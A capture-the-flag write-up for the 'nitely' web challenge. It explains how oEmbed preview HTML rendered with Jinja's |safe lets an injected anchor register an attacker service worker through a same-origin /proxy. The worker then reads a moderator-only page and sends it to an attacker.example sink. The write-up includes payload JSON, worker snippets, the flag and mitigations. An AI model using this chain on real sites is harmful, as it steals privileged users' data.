# nitely

**Connect with Me:** [LinkedIn](https://www.linkedin.com/in/abdelrhman-islam) | [YouTube](https://www.youtube.com/@3brhman_Islam) | [GitHub](https://github.com/AbdelrhmanIslam) | [Medium](https://medium.com/@abdelrhman.islam)

![Original diagram of the preview-to-service-worker attack chain](./nitely.svg)

*Original illustration based on the [MDN Service Worker API](https://developer.mozilla.org/en-US/docs/Web/API/Service_Worker_API) and OWASP's [XSS Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html); not a reproduced figure.*

## Summary

**Category:** Web  
**Vulnerability:** server-side preview injection combined with an unsafe service-worker bootstrap  
**Result:** the moderator browser can be induced to register an attacker-controlled worker that reads `/internal/review` and exfiltrates the response.

nitely accepts a URL, asks a server-side preview fetcher for oEmbed metadata, stores the returned `html`, and later renders `/submitted/<id>` for a headless moderator. The intended chain is:

```mermaid
flowchart LR
  A[Attacker submits public destination] --> B[Server fetches oEmbed]
  B --> C[Attacker html reaches preview_html]
  C --> D[Submitted page renders html with safe]
  D --> E[Bootstrap registers injected .preview-runtime href]
  E --> F[Same-origin service worker is installed]
  F --> G[Worker fetches /internal/review with moderator cookies]
  G --> H[Worker POSTs review HTML to attacker]
```

The public CTF flag recorded in the original writeup is:

```text
nite{th3_l4st_runt1m3_w1ns_563e64dc}
```

## Preconditions

1. The attacker can submit an HTTP(S) destination.
2. The destination is reachable by the application and exposes oEmbed discovery.
3. The destination and oEmbed JSON are public hosts. Private address access is disabled unless the deployment sets `PROXY_ALLOW_PRIVATE=1`.
4. The reviewer visits the submitted preview page. The queue bot is a browser with an authenticated moderator session.
5. The attacker can serve JavaScript with `application/javascript` and receive a cross-origin POST.

## Relevant source logic

### Submission and preview

`POST /links` validates `title` and `destination`, calls `fetch_preview()`, stores the result as `preview_html`, and dispatches the moderator:

```python
preview_html = fetch_preview(destination,
                             allow_private=current_app.config["PROXY_ALLOW_PRIVATE"],
                             timeout=PROXY_TIMEOUT)
database.execute(
    "INSERT INTO links (..., preview_html, ...) VALUES (...)",
    (..., preview_html, ...),
)
```

The `/submitted/<id>` template contains the critical sink:

```jinja
{% if link.preview_html %}
  {{ link.preview_html|safe }}
{% else %}
  {{ link.title }}
{% endif %}
```

`|safe` tells Jinja not to HTML-escape the stored value. Jinja's documented behavior is important here: automatic escaping is disabled only where a value is explicitly marked safe. See [Jinja: Working with automatic escaping](https://jinja.palletsprojects.com/en/stable/templates/#working-with-automatic-escaping).

The normal HTML CSP is also present:

```text
default-src 'self'; script-src 'self'; style-src 'self';
img-src 'self' data:; connect-src 'self'; worker-src 'self';
frame-ancestors 'none'; base-uri 'none'; form-action 'self'
```

It blocks inline script and cross-origin scripts on the page, but it permits same-origin script URLs.

### oEmbed behavior

The application import is `from preview import ... fetch_preview`. The checked-in `preview.py` is not the original handout behavior; the file says explicitly that it was reconstructed to match observed behavior. This is a reconstruction, not a first-party claim that it is the original deployed implementation.

The reconstructed implementation:

1. Fetches the destination.
2. Parses a `<link rel="alternate" type="application/json+oembed">`.
3. Resolves the oEmbed URL.
4. Fetches and JSON-decodes the oEmbed response.
5. Returns `payload["html"]` verbatim, without HTML sanitization.

Black-box behavior was used to distinguish that reconstructed logic from the observed deployment. Direct probes showed that the live sanitization of oEmbed HTML preserved an allowed anchor and removed or rewrote other elements. The reliable gadget found was:

```html
<a class="preview-runtime"
   href="/proxy?url=<publicly-reachable-encoded-url>/sw.js">preview</a>
```

Observed behavior:

| Probe | Result |
|---|---|
| Plain text | Preserved |
| `<b>` | Text retained, tag removed |
| `<a href="/x">` | `<a href="/x">` retained |
| `<iframe>`, `<img onerror>`, `<svg/onload>` | Removed or replaced by fallback |
| Anchor with `class="preview-runtime"` | Anchor and attributes retained |
| `javascript:` anchor | Rewritten to `#` |
| `onclick` and other event attributes | Removed |
| `<link class="preview-runtime">` | Removed |

This is the key observation for the exploit: unlike a disallowed element, an `<a>` can carry the `preview-runtime` class and a same-origin `/proxy?...` `href`.

## Root cause

The root vulnerability is a chain of three unsafe assumptions:

1. `preview_html` is untrusted metadata, yet it is rendered with Jinja's `|safe`.
2. The preview bootstrap assumes `.preview-runtime` is a trusted `<link>` and registers whichever matching element is last:

```js
const runtimes = document.querySelectorAll(".preview-runtime");
const config = runtimes[runtimes.length - 1];
const script = config.getAttribute("href");
navigator.serviceWorker.register(script, { scope: "/" });
```

The query does not validate the tag or origin. It also does not validate the script's path. Consequently, an injected `<a class="preview-runtime" href="/proxy?...">` replaces the legitimate last runtime entry.

3. `/proxy` is same-origin and is permitted to fetch arbitrary public URLs. It copies the upstream `Content-Type` and sets `X-Content-Type-Options: nosniff`. If the upstream is public and serves `application/javascript`, the browser accepts the response as a same-origin worker script.

The Service Worker API and its origin/scoping behavior are documented by MDN: [Service Worker API](https://developer.mozilla.org/en-US/docs/Web/API/Service_Worker_API).

## Exploit flow

### 1. Host a public oEmbed origin

The attacker origin provides:

```text
/                 HTML discovery page
/oembed.json      oEmbed JSON containing the injected <a>
/sw.js            worker JavaScript
/collect          exfiltration sink
```

The discovery page advertises:

```html
<link rel="alternate"
      type="application/json+oembed"
      href="https://attacker.example/oembed.json">
```

The oEmbed response contains:

```json
{
  "version": "1.0",
  "type": "rich",
  "title": "preview",
  "html": "<a class=\"preview-runtime\" href=\"/proxy?url=ENCODED_ATTACKER_SW_URL\">preview</a>"
}
```

`ENCODED_ATTACKER_SW_URL` must be the public URL for `/sw.js`, and it must be URL-encoded as the value of `/proxy?url=`.

### 2. Replace the runtime registration

The base template has a trusted first entry:

```html
<link class="preview-runtime" href="/preview.js">
```

The injected anchor is appended after it by `preview_html|safe`. `querySelectorAll()` returns both elements, and the bootstrap chooses the last one. It calls:

```js
navigator.serviceWorker.register(
  "/proxy?url=<attacker-sw-url>",
  { scope: "/" }
);
```

The proxy response is same-origin and carries JavaScript, so the browser registers a worker for the target origin.

### 3. Read the moderator-only page

The worker's install handler performs a credentialed same-origin fetch:

```js
const res = await fetch("/internal/review", {
  credentials: "include",
  cache: "no-store",
});
```

The moderator session is sent because this is same-origin and `credentials: "include"` is not limited by the cookie's `HttpOnly` flag. `HttpOnly` prevents JavaScript from reading `document.cookie`; it does not prevent credentialed browser fetches.

The worker then POSTs the response text to the attacker sink. The sink does not need a readable CORS response, so `mode: "no-cors"` is sufficient.

### 4. Wait for the review

`/admin/next` selects the lowest pending link and redirects the bot to its signed `/submitted/<id>` page. A clean instance therefore minimizes queue ambiguity. The worker install event can capture `/internal/review` immediately after registration, and a fetch interceptor can preserve the capture path for later navigation.

## Validation

Useful validation points are:

- The public oEmbed origin is reachable before submission.
- `/oembed.json` has `html` containing the runtime anchor.
- `/sw.js` responds as JavaScript and `/collect` accepts POST bodies.
- `/submitted/<id>` contains the injected anchor after the head runtime entry.
- Browser developer tools show a same-origin service worker with `/` scope.
- The worker captures a response containing the private-review content.
- The attacker records the content only; the replay should not depend on live cookies or instance-specific URLs.

## Observed behavior versus `preview.py`

The checked-in `preview.py` reconstructs a direct oEmbed flow: it returns JSON `html` verbatim. It does **not** implement the additional anchor-only sanitization inferred from the live probes. That distinction matters:

- **Observed deployment behavior:** It allowed the tested `<a class="preview-runtime" href="...">` construct and removed disallowed tags/unsafe attributes.
- **Reconstructed `preview.py`:** It says to return oEmbed `html` verbatim, and would therefore not itself reproduce the observed sanitizer boundary.

The sink in `submitted.html` is sufficient in both interpretations, but the exact sanitization in the live deployment should be reported as observed, not attributed to `preview.py` as implementation fact.

## Mitigation

1. Never render untrusted metadata with `|safe`. Render fields as structured text and keep Jinja autoescaping enabled.
2. Use a maintained HTML sanitizer if rich HTML is essential. Strip `class`, `id`, event handlers, `javascript:` URLs, and unknown elements/attributes.
3. Make the service-worker registration fixed to a server-generated, same-origin script. Do not inspect arbitrary matching DOM nodes or read a script URL from `href`.
4. Remove the `.preview-runtime` bootstrap or restrict registration to an exact `<link rel="...">` element with an allowlisted URL.
5. Do not expose an SSRF-style `/proxy` to public origins. If preview proxying is required, validate schemes and resolved addresses, block redirects to private/link-local/reserved ranges, cap sizes, and pin or restrict upstream hosts.
6. Run moderation in a separate, low-privilege browser/session. Do not give a browser that may render untrusted content access to private production secrets.
7. Apply an independent CSP and service-worker policy to sensitive routes. Even if CSP permits worker scripts, a fixed origin and fixed registration path should prevent untrusted HTML from gaining this capability.

The `/proxy` sink is SSRF-adjacent because it fetches operator-selected public URLs, but it is not the primary vulnerability: the exploit needs the unsafe same-origin proxy response and DOM-to-worker gadget. The Jinja sink and worker bootstrap are the XSS/service-worker root. These defenses also apply broadly:

- [OWASP — Server-Side Request Forgery Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html)
- [OWASP — Cross-Site Scripting Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html)
- [Flask — Security Considerations](https://flask.palletsprojects.com/en/stable/web-security/)

## References

- [GitHub Docs — Creating diagrams](https://docs.github.com/en/get-started/writing-on-github/working-with-advanced-formatting/creating-diagrams)
- [MDN — Service Worker API](https://developer.mozilla.org/en-US/docs/Web/API/Service_Worker_API)
- [Jinja documentation — Working with automatic escaping](https://jinja.palletsprojects.com/en/stable/templates/#working-with-automatic-escaping)
- [OWASP — Server-Side Request Forgery Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html)
- [OWASP — Cross-Site Scripting Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html)
- [Flask — Security Considerations](https://flask.palletsprojects.com/en/stable/web-security/)

---

**Connect with Me:** [LinkedIn](https://www.linkedin.com/in/abdelrhman-islam) | [YouTube](https://www.youtube.com/@3brhman_Islam) | [GitHub](https://github.com/AbdelrhmanIslam) | [Medium](https://medium.com/@abdelrhman.islam)
